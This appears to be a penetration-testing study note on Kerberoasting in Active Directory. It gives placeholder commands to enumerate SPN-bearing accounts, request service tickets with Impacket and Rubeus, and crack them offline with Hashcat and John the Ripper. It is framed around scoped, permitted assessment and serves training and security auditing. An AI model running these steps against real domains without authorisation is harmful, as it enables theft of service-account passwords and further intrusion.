# Kerberoasting

## Objective

Find accounts with Service Principal Names (SPNs), request service tickets using valid domain credentials, and audit the returned ticket material offline for weak service-account passwords.

## 1. How it works

A Service Principal Name identifies a service instance and is registered on the Active Directory account used by that service.

Example:

~~~text
MSSQLSvc/sql01.corp.example.local:1433
~~~

This SPN identifies an MSSQL service on sql01.corp.example.local using port 1433.

A normal authenticated domain user can generally request a service ticket for an SPN. The returned ticket contains encrypted material protected using the associated service account's Kerberos key. The requester does not need to know that service account's password just to request the ticket.

The returned material can then be audited offline. If the password is weak and recovered, it may provide a useful credential for further assessment.

**An SPN does not prove that an account has a weak password or that the account can log in to the service.** It is a lead for further investigation.

## 2. Prerequisites

- Valid domain credentials.
- Confirmed DNS domain FQDN and Domain Controller.
- Network access to the KDC, normally TCP/UDP 88, and sufficient directory visibility to enumerate SPNs.
- One or more SPN-bearing accounts.
- Permission to request and audit service-ticket material.

The authentication account and the SPN-bearing account are not necessarily the same account.

## 3. Enumerate SPN-bearing accounts

### Kali / Linux, Impacket

~~~bash
# Query Active Directory for accounts with registered SPNs.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__
~~~

Impacket normally prompts for the password if it is not included in the target argument. Prefer the prompt to avoid putting a real password directly into shell history.

### Windows, PowerShell

Requires the ActiveDirectory PowerShell module and sufficient directory visibility.

~~~powershell
# Find user accounts that have at least one SPN registered.
Get-ADUser -Filter {ServicePrincipalName -like "*"} -Properties ServicePrincipalName |
    Select-Object SamAccountName, ServicePrincipalName
~~~

### Windows, CMD.exe

~~~cmd
REM Query the directory for registered SPNs.
setspn.exe -Q */*
~~~

setspn -Q queries for SPNs matching the supplied pattern. Its output format is not identical to the PowerShell cmdlet, but it is a native CMD-compatible way to inspect registered SPNs.

## 4. Request service-ticket material

### Case A: request material for discovered SPN accounts

~~~bash
# Request TGS material for the SPN-bearing accounts discovered in AD.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -request -outputfile tgs.txt
~~~

### Case B: request material for one specific SPN account

If enumeration returned an account such as svc_sql, use -request-user to select it.

~~~bash
# Request a service ticket for one named SPN-bearing account.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -request-user __SPN_ACCOUNT__ -outputfile one-tgs.txt
~~~

In both commands, __USERNAME__ is the valid domain account used to authenticate to AD. __SPN_ACCOUNT__ is the account associated with the service ticket you want to request.

### Windows alternative: Rubeus

**PowerShell**

~~~powershell
# Request Kerberoast material for one SPN-bearing account.
.\Rubeus.exe kerberoast /user:__SPN_ACCOUNT__ /nowrap
~~~

**CMD.exe**

~~~cmd
REM Request Kerberoast material for one SPN-bearing account.
Rubeus.exe kerberoast /user:__SPN_ACCOUNT__ /nowrap
~~~

| Part | Type | Meaning |
|---|---|---|
| kerberoast | Rubeus action | Finds/request service-ticket material for SPN-bearing accounts |
| /user | Option | Selects one SPN-bearing account |
| /nowrap | Option | Keeps long ticket output on one line |

Rubeus can also operate against multiple discovered accounts depending on the build and options. Check the installed build's help and confirm which accounts it actually targeted.

## 5. Understand the Impacket options

| Part | Type | Meaning |
|---|---|---|
| impacket-GetUserSPNs | Tool | Queries AD for accounts with SPNs and can request service tickets |
| __DOMAIN_FQDN__/__USERNAME__ | Target argument | Valid domain account used to authenticate |
| -dc-ip | Flag | Domain Controller IP address |
| -request | Flag | Requests TGS material for discovered SPN accounts |
| -request-user | Flag | Requests material for one named SPN-bearing account |
| -outputfile | Flag | Saves the returned ticket material |

## 6. Understand the output

An enumeration result may look like:

~~~text
ServicePrincipalName                          Name
-------------------------------------------------------
MSSQLSvc/sql01.corp.example.local:1433        svc_sql
HTTP/web01.corp.example.local                 svc_web
~~~

This means:
- svc_sql is the AD account associated with the shown MSSQL SPN.
- svc_web is the AD account associated with the shown HTTP SPN.

When ticket material is returned, note the account name, SPN and encryption type. A common RC4/etype 23 Hashcat format begins with $krb5tgs$23$.

A returned ticket confirms that the KDC issued ticket material. It does **not** prove the service-account password is weak or that the account has privileged access.

## 7. Offline password auditing

For the common etype 23 TGS format:

**Kali / Linux, Hashcat**

~~~bash
# Audit Kerberos 5 TGS-REP etype 23 material with Hashcat mode 13100.
hashcat -m 13100 tgs.txt __WORDLIST__

# Display values recovered by the audit.
hashcat -m 13100 tgs.txt --show
~~~

**Kali / Linux, John the Ripper**

~~~bash
# Audit Kerberos TGS material with John's krb5tgs format.
john --format=krb5tgs --wordlist=__WORDLIST__ tgs.txt

# Display any recovered values.
john --show --format=krb5tgs tgs.txt
~~~

Hashcat mode 13100 is for the common $krb5tgs$23$ format. AES ticket material uses different formats/modes. Inspect the hash prefix and the installed tool's format support before choosing a mode.

Offline cracking does not send repeated password guesses to the Domain Controller. The service-ticket request itself can still be logged and monitored.

## 8. After a password is recovered

1. Record which SPN and AD account the password belongs to.
2. Validate the credential against its intended service context first.
3. Determine whether it is a domain account, local account or a separate application credential.
4. Test only relevant exposed services that are in scope.
5. Enumerate the account's group memberships, permissions and reachable services.

A cracked service-account password is not automatically Domain Admin and does not automatically provide code execution on the host.

Use the [AD Decision Guide](../AD-Decision-Guide.md) for the credential-validation workflow.

## 9. Common problems

| Symptom | Checks |
|---|---|
| No SPN accounts returned | Check credentials, domain FQDN, DC reachability and directory visibility |
| SPN found but no ticket output | Check request options, tool version, account state and error text |
| Username/password authentication fails | Confirm the credential, account format, domain and lockout state |
| Hashcat rejects the line | Inspect the prefix and use the correct mode for the encryption type |
| Ticket does not crack | The password may be strong or absent from the wordlist |
| Service name cannot be resolved later | Use the service hostname matching the SPN and verify DNS |

## OSCP notes

Prioritise identifying the SPN and its owning account before requesting ticket material. Keep separate:
- The account used to authenticate to Active Directory.
- The account that owns the SPN.
- The host and service named in the SPN.

Kerberoasting is an offline password-auditing path. It is not, by itself, remote code execution or privilege escalation.

## References

- [Impacket - GetUserSPNs.py](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py)
- [Rubeus - Roasting](https://specterops.gitbook.io/ghostpack/rubeus/roasting)
- [Microsoft - setspn command](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/setspn)
- [Hashcat example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
